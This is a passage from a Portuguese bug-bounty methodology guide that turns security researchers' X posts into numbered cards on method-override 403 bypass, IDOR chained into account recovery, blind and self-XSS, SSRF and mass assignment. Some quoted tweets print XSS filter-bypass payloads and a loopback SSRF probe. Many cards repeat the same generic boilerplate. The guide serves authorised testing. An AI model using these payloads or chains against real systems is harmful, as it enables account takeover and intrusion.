**Princípio e por que importa.** O path/método visível é filtrado; o override interno não. A ACL do verbo errado é a falha. Distinta da troca direta de método (182872): aqui o verbo HTTP externo permanece e o header muda o verbo lógico.

**Quando se aplica.** APIs atrás de gateways que documentam method override.

**Como validar em alvo autorizado ou laboratório.** 1) Ache um POST 403 em recurso sensível. 2) Adicione X-HTTP-Method-Override: PUT (ou _method=PUT). 3) Veja se a escrita passa. 4) Conta sua.

**Exemplo hipotético.** Hipótese: POST /users/B 403; com Override: PUT atualiza o display_name de B.

**Evidência e critério de sucesso.** Os dois requests.

**Armadilha e falso positivo.** Só em lab/autorizado; reverta o campo.

**Fonte no X.** [@x0_abdo — 28/08/2025 — post](https://x.com/x0_abdo/status/1961036042653270342)

*Resumo fiel do post:* @x0_abdo: algumas APIs respeitam X-HTTP-Method-Override: PUT e transformam um 403 em acesso total ao recurso.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 694. Pare de testar EPs isolados: encadeie IDOR que vaza user_id com fluxos de auth/recovery que confiam nesse id

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** Um IDOR “baixo” vira ATO quando um segundo fluxo trata o id vazado como prova de identidade. A cadeia é o finding; cada elo sozinho parece low. Distinta de BOLA simples (602) e de proof-by-contradiction de sessão: o leitor monta explicitamente elo1→elo2.

**Quando se aplica.** Quando há IDOR de identificador e fluxos de reset/login/magic-link que aceitam user_id/uid.

**Como validar em alvo autorizado ou laboratório.** 1) Prove o IDOR do id na sua conta B (leitura mínima). 2) Localize recovery/login que recebe esse id. 3) Tente a cadeia só entre contas suas. 4) Evidência dos dois elos. 5) Não tome conta alheia.

**Exemplo hipotético.** Hipótese: GET /api/users/B vaza uid; POST /recovery/start {uid} envia o link à caixa que você controla na cadeia de teste.

**Evidência e critério de sucesso.** Os dois requests e o efeito na conta B sua.

**Armadilha e falso positivo.** Reportar só o IDOR sem o segundo elo subestima o impacto — e vice-versa sem o IDOR não fecha.

**Fonte no X.** [@whotfbunny — 29/08/2026 — post](https://x.com/whotfbunny/status/2093788579722154179)

*Resumo fiel do post:* @whotfbunny: tip avançada — pare de testar endpoints isolados; encadeie. Padrão comum: (1) IDOR que expõe user_id de outro; (2) fluxos de autenticação/recovery que aceitam ou confiam nesse id.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## XSS e cliente

### 652. Blind XSS: inclua no payload o nome do programa e o endpoint de inserção — quando disparar semanas depois, você agradece

**Categoria:** XSS e cliente

**Princípio e por que importa.** Callbacks cegos sem contexto viram finding órfão. Metadados no payload fecham a cadeia evidência↔sink. Distinta de Collaborator genérico: o procedimento é rotular o payload com programa+endpoint.

**Quando se aplica.** Todo blind XSS em alvo autorizado.

**Como validar em alvo autorizado ou laboratório.** 1) Monte o canário com programa+path. 2) Envie só em sinks autorizados. 3) Ao callback, case com o rótulo. 4) Não coloque PII de terceiros no payload.

**Exemplo hipotético.** Hipótese: o callback traz "progX|/support/ticket" e você retoma o report certo.

**Evidência e critério de sucesso.** O payload rotulado e o hit.

**Armadilha e falso positivo.** Payload em sink OOS ou de outro hunter polui o corpus.

**Fonte no X.** [@Rhynorater — 30/03/2018 — post](https://x.com/Rhynorater/status/979715443303833600)

*Resumo fiel do post:* @Rhynorater: se enviar blind XSS, inclua o nome da empresa/programa e o endpoint de inserção no texto do payload; quando disparar depois, você sabe de onde veio.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 654. Bug bounty protip: stop your browser snitching on your XSS findings with a proxy match/replace rule

**Categoria:** XSS e cliente

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@albinowax — 01/11/2017 — post](https://x.com/albinowax/status/925743148600647680)

*Resumo fiel do post:* @albinowax: Bug bounty protip: stop your browser snitching on your XSS findings with a proxy match/replace rule

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 657. Move things out of their usual place.

**Categoria:** XSS e cliente

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@BRuteLogic — 01/06/2022 — post](https://x.com/BRuteLogic/status/1531997433244393474)

*Resumo fiel do post:* @BRuteLogic: #XSS #Bypass #Tip Move things out of their usual place.  In examples below both the payload and ">" are misplaced on purpose:  <Img Src="//X55.is/> "OnError=import(src)//  <Img Src="javascript:alert(1)> 1"OnError=locatio…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 658. JS Payload w/o Parentheses #XSS

**Categoria:** XSS e cliente

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@BRuteLogic — 11/08/2021 — post](https://x.com/BRuteLogic/status/1425464987603046400)

*Resumo fiel do post:* @BRuteLogic: JS Payload w/o Parentheses #XSS  [].pop.constructor`alert\x281\x29```

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 690. XSS payload injection points matter

**Categoria:** XSS e cliente

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@therceman — 04/07/2025 — post](https://x.com/therceman/status/1941241472147390878)

*Resumo fiel do post:* @therceman: Bug Bounty Tip   XSS payload injection points matter

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 695. Self-XSS + clickjacking: a UI drag-and-drop pode fazer a vítima colar/ativar o self-XSS sem “digitar o payload”

**Categoria:** XSS e cliente

**Princípio e por que importa.** Self-XSS sozinho é dismissed; clickjacking sozinho é low. Juntos, a vítima interage com uma UI falsa que dispara o sink na origem alvo. Distinta de clickjacking genérico e de self-XSS isolado: o mecanismo é a combinação drag-drop/UI redressing → sink self.

**Quando se aplica.** Quando há um sink self-XSS (console, profile pegajoso) e frames permitidos.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o self-XSS na sua conta. 2) Em lab, monte um frame que induza a ação (drag-drop) sobre o sink. 3) Prove com canário. 4) Só se XFO/CSP permitirem frame. 5) Evidência mínima.

**Exemplo hipotético.** Hipótese: o perfil aceita JS na bio (self); um frame transparente faz a vítima “soltar” o valor no campo.

**Evidência e critério de sucesso.** O frame + o canário na sessão da conta de teste.

**Armadilha e falso positivo.** Sem bypass de frame ancestors, a cadeia não fecha. Não reporte self-XSS puro como P1.

**Fonte no X.** [@Yassineaboukir — 24/09/2016 — post](https://x.com/Yassineaboukir/status/779848475383042048)

*Resumo fiel do post:* @Yassineaboukir: jogo humilde de drag-and-drop para explorar Self-XSS via Clickjacking (PoC).

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 696. A maioria dos “XSS payloads” é inútil: o que importa é o cenário específico + ofuscação, não a wordlist

**Categoria:** XSS e cliente

**Princípio e por que importa.** Wordlists genéricas testam o mesmo mecanismo N vezes. O ganho está em casar o contexto (atributo, JS, template) com a ofuscação certa. Distinta de fichas de gadget específico (314/463): aqui a decisão metodológica é abandonar a wordlist cega em favor de cenário+ofuscação.

**Quando se aplica.** Quando alert(1) genérico morre no filtro mas o sink claramente reflete.

**Como validar em alvo autorizado ou laboratório.** 1) Classifique o contexto (HTML/attr/JS/template). 2) Escolha 1–2 ofuscações do cenário, não 200 payloads. 3) Canário. 4) Consulte a cheat sheet do autor só como mapa de cenários, sem copiar kits.

**Exemplo hipotético.** Hipótese: em atributo com aspas filtradas, uma ofuscação de quebra de contexto funciona; 50 variants de <script> não.

**Evidência e critério de sucesso.** O contexto + o único payload que passou.

**Armadilha e falso positivo.** Cheat sheet ≠ autorização para furar WAF de borda como meta.

**Fonte no X.** [@BRuteLogic — 29/08/2023 — post](https://x.com/BRuteLogic/status/1696515745004524014)

*Resumo fiel do post:* @BRuteLogic: a maioria dos vetores/payloads XSS por aí é simplesmente inútil — agrupam a mesma coisa e o filtro pega fácil. O que importa são cenários específicos e ofuscação. Por isso a XSS cheat sheet do autor.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## SSRF e validação de impacto

### 614. Test SSRF through URL-based features.

**Categoria:** SSRF e validação de impacto

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 12/09/2026 — post](https://x.com/NitinGavhane_/status/2098844124401307742)

*Resumo fiel do post:* @NitinGavhane_: Day 21/999 — Bug Bounty Tip  Test SSRF through URL-based features.  Don't look only for parameters named:  "url=" "uri=" "link="  Look for functionality that makes the server fetch something:  → Webhooks → URL previews →…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 615. Test webhooks. They're often overlooked because the UI makes them look harmless. Map: create/edit/delete webho

**Categoria:** SSRF e validação de impacto

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 13/09/2026 — post](https://x.com/NitinGavhane_/status/2099257575829336210)

*Resumo fiel do post:* @NitinGavhane_: Day 22/999 — Test webhooks. They're often overlooked because the UI makes them look harmless. Map: create/edit/delete webhook, change destination, trigger event, retry delivery, view delivery logs. Then test who can crea…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 631. Test SSRF protection in URL-fetching features. Features that fetch external URLs can expose backend services i

**Categoria:** SSRF e validação de impacto

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 24/10/2026 — post](https://x.com/NitinGavhane_/status/2113908921371075024)

*Resumo fiel do post:* @NitinGavhane_: Day 61/999 — Test SSRF protection in URL-fetching features. Features that fetch external URLs can expose backend services if destination validation is weak.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 667. SSRF via URL Input Signals. Look for URL/file params like ?url=, ?image=, ?webhook=, and PDF/screenshot genera

**Categoria:** SSRF e validação de impacto

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112775562980987214)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: SSRF via URL Input Signals. Look for URL/file params like ?url=, ?image=, ?webhook=, and PDF/screenshot generators that fetch remote content. Test payload: http://127.0.0.1:80 — a different response, timi…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Metodologia e mapa

### 601. Não caçe só endpoints — caçe trust boundaries (frontend↔API↔usuário↔serviço interno)

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A superfície interessante está onde uma camada confia cegamente na outra. Endpoint enum lista portas; trust-boundary enum lista decisões de confiança. Distinta da recon de paths (300/604): aqui a pergunta muda de "o que existe?" para "quem confia em quem?".

**Quando se aplica.** No início do mapa e sempre que um fluxo cruzar UI, API, outro usuário ou serviço interno.

**Como validar em alvo autorizado ou laboratório.** 1) Liste os atores (browser, API, user A/B, job interno). 2) Para cada aresta, pergunte o que é confiado sem revalidar. 3) Escolha uma aresta e teste a quebra na sua sessão. 4) Evidência mínima.

**Exemplo hipotético.** Hipótese: o frontend manda role=user e a API aceita role=admin no mesmo body — a trust boundary frontend→API falhou.

**Evidência e critério de sucesso.** O diagrama de arestas e o request que prova a confiança cega.

**Armadilha e falso positivo.** Mapa sem teste vira ensaio. Sempre amarre a uma evidência na sua conta.

**Fonte no X.** [@NitinGavhane_ — 24/08/2026 — post](https://x.com/NitinGavhane_/status/2091994543973654941)

*Resumo fiel do post:* @NitinGavhane_ (Day 1/999): não caçe só endpoints; caçe trust boundaries — o que o frontend, a API, um usuário e o backend confiam uns nos outros.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 607. Don't ignore file upload functionality.

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 29/08/2026 — post](https://x.com/NitinGavhane_/status/2093782257798635599)

*Resumo fiel do post:* @NitinGavhane_: Day 8/999 — Bug Bounty Tip  Don't ignore file upload functionality.  A profile picture, document, resume, attachment, or import feature can expose a much larger attack surface.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 619. Test security boundaries between web and mobile APIs. A mobile app may expose APIs that aren't obvious from th

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 19/09/2026 — post](https://x.com/NitinGavhane_/status/2101402058163368388)

*Resumo fiel do post:* @NitinGavhane_: Day 28/999 — Test security boundaries between web and mobile APIs. A mobile app may expose APIs that aren't obvious from the web application. Map: mobile API endpoints, API versions, authentication methods, object identi…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 622. Test account recovery and email change workflows. Changing an email address can be just as security-sensitive 

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 27/09/2026 — post](https://x.com/NitinGavhane_/status/2104087236031685102)

*Resumo fiel do post:* @NitinGavhane_: Day 35/999 — Test account recovery and email change workflows. Changing an email address can be just as security-sensitive as resetting a password. Investigate: email change verification, old email notifications, re-auth…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 624. Test API mass assignment vulnerabilities.

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 02/10/2026 — post](https://x.com/NitinGavhane_/status/2105885188970647705)

*Resumo fiel do post:* @NitinGavhane_: Day 40/999 — Bug Bounty Tip  Test API mass assignment vulnerabilities.  Some APIs accept more fields than the frontend exposes.  Look for fields such as:  1. role 2. is_admin 3. account_status 4. email_verified 5. user_i…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 629. Test API secrets and sensitive data exposure.

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 16/10/2026 — post](https://x.com/NitinGavhane_/status/2111016526698688878)

*Resumo fiel do post:* @NitinGavhane_: Day 53/999 — Bug Bounty Tip  Test API secrets and sensitive data exposure.  Credentials and tokens can leak through places developers often overlook.  #BugBounty #CyberSecurity #InfoDisclosure #AppSec #EthicalHacking

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 645. -Tip 18/31- Before a pentest, I always: 1. Use Burp to catch browser traffic 2. Use the target app legitimatel

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 18/07/2021 — post](https://x.com/InonShkedy/status/1416934633892159496)

*Resumo fiel do post:* @InonShkedy: -Tip 18/31- Before a pentest, I always: 1. Use Burp to catch browser traffic 2. Use the target app legitimately, trying to use all buttons, views, dashboards 3. Use Burp Tree View to understand better the app

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 646. -API Tip 3/10- "detailed errors" worst case scenario & why you should always look for them: During pentest (e-

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

